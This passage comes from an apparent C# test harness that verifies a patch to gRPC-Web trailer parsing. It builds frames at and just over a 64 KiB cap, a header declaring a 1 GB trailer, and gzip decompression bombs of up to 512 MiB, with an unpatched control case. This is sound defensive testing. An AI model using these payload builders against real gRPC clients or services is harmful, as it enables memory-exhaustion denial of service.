                    ResponseBody = Concat(MessageFrame(ReplyPayload), TrailerFrame(compressed: true, GzipBytes(TrailerExactSize(2 * 1024)))),
                    GrpcEncoding = "gzip"
                };

            case "R_boundary_exact":
                // Exactly at the repair cap (65536 B): must be accepted.
                return new Plan
                {
                    Kind = "repair: trailer frame exactly at cap (65536 B) accepted",
                    ResponseBody = Concat(MessageFrame(ReplyPayload), TrailerFrame(compressed: false, TrailerExactSize(65536))),
                    GrpcEncoding = null
                };

            case "R_boundary_plus1":
                return new Plan
                {
                    Kind = "repair: trailer frame one byte over cap (65537 B) rejected",
                    ResponseBody = Concat(MessageFrame(ReplyPayload), TrailerFrame(compressed: false, TrailerExactSize(65537))),
                    GrpcEncoding = null
                };

            case "R_H_trailer_len_1GB":
                return new Plan
                {
                    Kind = "repair: declared trailer length 1e9 rejected before allocation",
                    ResponseBody = Concat(MessageFrame(ReplyPayload), TrailerHeader(length: 1_000_000_000))
                };

            case "R_H_compressed_bomb_512k":
            {
                // Compressed trailer over the repair cap: rejected before the frame is read.
                var bomb = GzipZeros(512L * 1024 * 1024);
                return new Plan
                {
                    Kind = "repair: ~512 KiB compressed trailer (over cap) rejected",
                    ResponseBody = Concat(MessageFrame(ReplyPayload), TrailerFrame(compressed: true, bomb)),
                    GrpcEncoding = "gzip"
                };
            }

            case "R_H_compressed_bomb_4m":
            {
                // Compressed trailer under the frame cap (~40 KiB) that expands to 4 MiB:
                // exercises the bounded decompression path, not the frame-length bound.
                return new Plan
                {
                    Kind = "repair: ~40 KiB compressed trailer expanding to 4 MiB rejected by decompression bound",
                    ResponseBody = Concat(MessageFrame(ReplyPayload), TrailerFrame(compressed: true, GzipZeros(4L * 1024 * 1024))),
                    GrpcEncoding = "gzip"
                };
            }

            case "R_H_compressed_bomb_8k":
            {
                // Fastest-level gzip of 8 MiB is ~81 KiB, so this hits the frame-length bound.
                return new Plan
                {
                    Kind = "repair: ~81 KiB compressed trailer (over frame cap) rejected",
                    ResponseBody = Concat(MessageFrame(ReplyPayload), TrailerFrame(compressed: true, GzipZeros(8L * 1024 * 1024))),
                    GrpcEncoding = "gzip"
                };
            }

            case "R_S_stream_benign":
            case "R_S_stream_H_trailer_len_1GB":
            case "R_S_stream_H_compressed_bomb_512k":
            {
                // Repair coverage for the server-streaming call shape (same trailer site at stream completion).
                var frame = MessageFrame(ReplyPayload);
                var content = arm switch
                {
                    "R_S_stream_H_trailer_len_1GB" => Concat(frame, frame, TrailerHeader(length: 1_000_000_000)),
                    "R_S_stream_H_compressed_bomb_512k" => Concat(frame, frame, TrailerFrame(compressed: true, GzipZeros(512L * 1024 * 1024))),
                    _ => Concat(frame, frame, TrailerFrame(compressed: false, Encoding.ASCII.GetBytes(TrailerStatusOk + "x-legit: yes\r\n")))
                };
                return new Plan
                {
                    Kind = "repair: server-streaming " + arm,
                    ResponseBody = content,
                    GrpcEncoding = arm == "R_S_stream_H_compressed_bomb_512k" ? "gzip" : null,
                    StreamMessageFrames = 2
                };
            }

            case "U_S_stream_E_bomb":
            {
                // Unpatched control for the repair run: streaming call + compressed trailer bomb.
                var frame = MessageFrame(ReplyPayload);
                return new Plan
                {
                    Kind = "unpatched: server-streaming + compressed trailer bomb",
                    ResponseBody = Concat(frame, frame, TrailerFrame(compressed: true, GzipZeros(512L * 1024 * 1024))),
                    GrpcEncoding = "gzip",
                    StreamMessageFrames = 2
                };
            }

            default:
                throw new ArgumentException("unknown arm: " + arm);
        }
    }

    private static int ParseTrailingInt(string text)
    {
        var end = 0;
        while (end < text.Length && char.IsDigit(text[end]))
        {
            end++;
        }
        return end > 0 && int.TryParse(text.Substring(0, end), out var value) ? value : 1;
    }

    // gRPC-Web frame helpers. Frame layout: [flags 1B][length 4B BE][payload];
    // bit 7 of flags = trailers frame, bit 0 = compressed.
    private static byte[] MessageHeader(bool compressed, int length)
    {
        var bytes = new byte[5];
        bytes[0] = (byte)(compressed ? 1 : 0);
        BinaryPrimitives.WriteUInt32BigEndian(bytes.AsSpan(1), (uint)length);
        return bytes;
    }

    private static byte[] MessageFrame(byte[] payload)
    {
        var bytes = new byte[5 + payload.Length];
        bytes[0] = 0;
        BinaryPrimitives.WriteUInt32BigEndian(bytes.AsSpan(1), (uint)payload.Length);
        payload.CopyTo(bytes.AsSpan(5));
        return bytes;
    }

    private static byte[] TrailerFrame(bool compressed, byte[] text)
    {
        var bytes = new byte[5 + text.Length];
        bytes[0] = (byte)(0x80 | (compressed ? 1 : 0));
        BinaryPrimitives.WriteUInt32BigEndian(bytes.AsSpan(1), (uint)text.Length);
        text.CopyTo(bytes.AsSpan(5));
        return bytes;
    }

    private static byte[] TrailerHeader(int length)
    {
        var bytes = new byte[5];
        bytes[0] = 0x80;
        BinaryPrimitives.WriteUInt32BigEndian(bytes.AsSpan(1), (uint)length);
        return bytes;
    }

    // Builds a syntactically valid trailer block of exactly 'size' ASCII bytes.
    private static byte[] TrailerExactSize(int size)
    {
        var sb = new StringBuilder();
        sb.Append(TrailerStatusOk);
        var i = 0;
        while (sb.Length + 100 < size)
        {
            sb.Append("x-legit-").Append(i++).Append(": ").Append('a', 60).Append("\r\n");
        }
        var name = "x-fill-" + i + ": ";
        var need = size - sb.Length - name.Length - 2;
        if (need < 0)
        {
            throw new InvalidOperationException("fill math failed for size " + size);
        }
        sb.Append(name).Append('a', need).Append("\r\n");
        var bytes = Encoding.ASCII.GetBytes(sb.ToString());
        if (bytes.Length != size)
        {
            throw new InvalidOperationException("exact trailer size mismatch: " + bytes.Length + " != " + size);
        }
        return bytes;
    }

    private static byte[] Concat(params byte[][] parts)
    {
        var total = 0;
        foreach (var part in parts)
        {
            total += part.Length;
        }
        var result = new byte[total];
        var offset = 0;
        foreach (var part in parts)
        {
            part.CopyTo(result.AsSpan(offset));
            offset += part.Length;
        }
        return result;
    }

    private static byte[] GzipBytes(byte[] data)
    {
        using var output = new MemoryStream();
        using (var gzip = new GZipStream(output, CompressionLevel.Fastest, leaveOpen: true))
        {
            gzip.Write(data, 0, data.Length);
        }
        return output.ToArray();
    }

    private static byte[] GzipZeros(long byteCount)
    {
        using var output = new MemoryStream();
        using (var gzip = new GZipStream(output, CompressionLevel.Fastest, leaveOpen: true))
        {
            var chunk = new byte[1024 * 1024];
            long remaining = byteCount;
            while (remaining > 0)
            {
                var count = (int)Math.Min(chunk.Length, remaining);
                gzip.Write(chunk, 0, count);
                remaining -= count;
            }
        }
        return output.ToArray();
    }

    private static byte[] DeflateZeros(long byteCount)
    {
        using var output = new MemoryStream();
        using (var deflate = new DeflateStream(output, CompressionLevel.Fastest, leaveOpen: true))
        {
            var chunk = new byte[1024 * 1024];
            long remaining = byteCount;
            while (remaining > 0)
            {
                var count = (int)Math.Min(chunk.Length, remaining);
                deflate.Write(chunk, 0, count);
                remaining -= count;
            }
        }
        return output.ToArray();
    }

    private static void PrintAssembly(string name, Assembly assembly)
    {
        var informational = assembly.GetCustomAttribute<AssemblyInformationalVersionAttribute>()?.InformationalVersion ?? "(unknown)";
        var sha = "";
        try
        {
            var location = assembly.Location;
            if (!string.IsNullOrEmpty(location))
            {
                sha = Sha(File.ReadAllBytes(location));
            }
        }
        catch
        {
            sha = "(unreadable)";
        }
        Console.WriteLine("U29R2|ASM|" + name + "|" + assembly.GetName().Version + "|" + informational + "|SHA256=" + sha);
    }

    private static string Sha(byte[] bytes)
    {
        return Convert.ToHexString(SHA256.HashData(bytes));
    }

    private static string OneLine(string value)
    {
        return value.Replace('\r', ' ').Replace('\n', ' ');
    }
}
